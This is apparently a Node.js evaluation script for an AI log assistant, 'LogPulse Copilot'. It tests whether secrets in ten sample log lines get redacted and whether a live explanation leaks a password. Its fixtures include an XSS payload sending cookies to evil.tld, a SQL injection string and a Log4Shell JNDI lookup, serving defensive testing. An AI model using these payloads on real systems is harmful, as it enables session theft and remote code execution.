/**
 * Đánh giá khả năng bảo vệ dữ liệu nhạy cảm & độ chính xác cấu trúc của Trợ lý AI LogPulse Copilot.
 */
import os from 'os';
import path from 'path';
import fs from 'fs';
import { fileURLToPath } from 'url';
import dotenv from 'dotenv';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
dotenv.config({ path: path.resolve(__dirname, '../.env') });

process.env.NODE_ENV = 'test';
process.env.SQLITE_DB_PATH = path.join(os.tmpdir(), `logpulse_ai_eval_${Date.now()}.sqlite`);

const { sanitizeAiPayloadText, explainLog } = await import('../search-api/aiService.js');

const TEST_CASES = [
  { id: 'AI-01', service: 'auth-service', level: 'ERROR', message: 'JWT signature verification failed for Bearer eyJhbGciOiJIUzI1NiJ9.secretpayload123', secret: 'secretpayload123' },
  { id: 'AI-02', service: 'db-proxy', level: 'FATAL', message: 'PostgreSQL connection refused password=ProdRootPass99! host=10.0.1.5:5432', secret: 'ProdRootPass99!' },
  { id: 'AI-03', service: 'payment-api', level: 'ERROR', message: 'Stripe webhook error with api_key=sk_live_51ABCXYZ999 timeout exceeded', secret: 'sk_live_51ABCXYZ999' },
  { id: 'AI-04', service: 'gateway', level: 'WARN', message: 'Detected XSS attempt: <script>fetch("https://evil.tld?c="+document.cookie)</script> access_token=tok_9988', secret: 'tok_9988' },
  { id: 'AI-05', service: 'orders', level: 'ERROR', message: "SQL injection payload blocked: ' OR '1'='1 -- token=abc123def456", secret: 'abc123def456' },
  { id: 'AI-06', service: 'worker', level: 'FATAL', message: 'Out of memory error while buffering Java heap space secret=heapSecretKey', secret: 'heapSecretKey' },
  { id: 'AI-07', service: 'hdfs-datanode', level: 'ERROR', message: 'Receiving block blk_7503483334287303044 failed: Connection reset by peer', secret: null },
  { id: 'AI-08', service: 'bgl-kernel', level: 'FATAL', message: 'instruction cache parity error detected on core 0 Basic dXNlcjpwYXNzMTIz', secret: 'dXNlcjpwYXNzMTIz' },
  { id: 'AI-09', service: 'search-api', level: 'ERROR', message: 'Log4Shell probe ${jndi:ldap://192.168.1.99:1389/Exploit} passwd=rootpass', secret: 'rootpass' },
  { id: 'AI-10', service: 'billing', level: 'ERROR', message: 'Deadlock found when trying to get lock on table invoices refresh_token=rf_778899', secret: 'rf_778899' }
];

async function run() {
  console.log('=== ĐÁNH GIÁ BẢO MẬT & CẤU TRÚC LOGPULSE COPILOT (10 MẪU ĐẠI DIỆN) ===\n');
  let sanitizedPass = 0;
  let totalWithSecret = 0;
  const rows = [];

  for (const tc of TEST_CASES) {
    const cleaned = sanitizeAiPayloadText(tc.message);
    const hasSecret = Boolean(tc.secret);
    let maskedOk = true;
    if (hasSecret) {
      totalWithSecret++;
      maskedOk = !cleaned.includes(tc.secret) && cleaned.includes('***REDACTED***');
      if (maskedOk) sanitizedPass++;
    }
    rows.push({
      ID: tc.id,
      Service: tc.service,
      HasSecret: hasSecret,
      SecretRedacted: hasSecret ? maskedOk : 'N/A',
      SanitizedPreview: cleaned.slice(0, 68)
    });
  }

  console.table(rows);
  const report = {
    generated_at: new Date().toISOString(),
    total_cases: TEST_CASES.length,
    secret_bearing_cases: totalWithSecret,
    secret_redacted_pass: sanitizedPass,
    secret_redaction_rate: totalWithSecret > 0 ? Number((sanitizedPass / totalWithSecret).toFixed(4)) : 1,
    has_live_ai_keys: Boolean(process.env.GROQ_API_KEY || process.env.GEMINI_API_KEY)
  };

  // Thử gọi 1 mẫu thực tế nếu có API key để đo độ trễ & 4 mục RCA
  if (report.has_live_ai_keys) {
    const t0 = Date.now();
    try {
      const rca = await explainLog(TEST_CASES[1]);
      report.live_rca_sample = {
        success: true,
        provider: rca.provider,
        latency_ms: Date.now() - t0,
        contains_4_sections: /Ý nghĩa/i.test(rca.text) && /Nguyên nhân/i.test(rca.text) && /Mức độ/i.test(rca.text) && /Khắc phục/i.test(rca.text),
        leaked_secret: rca.text.includes('ProdRootPass99!')
      };
    } catch (err) {
      report.live_rca_sample = { success: false, error: err.message };
    }
  }

  const outPath = path.join(__dirname, 'ai_copilot_eval_summary.json');
  try {
    fs.writeFileSync(outPath, JSON.stringify(report, null, 2), 'utf-8');
  } catch {
    fs.writeFileSync(path.join(os.tmpdir(), 'ai_copilot_eval_summary.json'), JSON.stringify(report, null, 2), 'utf-8');
  }
  console.log('\n[Summary]:', JSON.stringify(report, null, 2));
}

run().catch((err) => {
  console.error(err);
  process.exit(1);
});
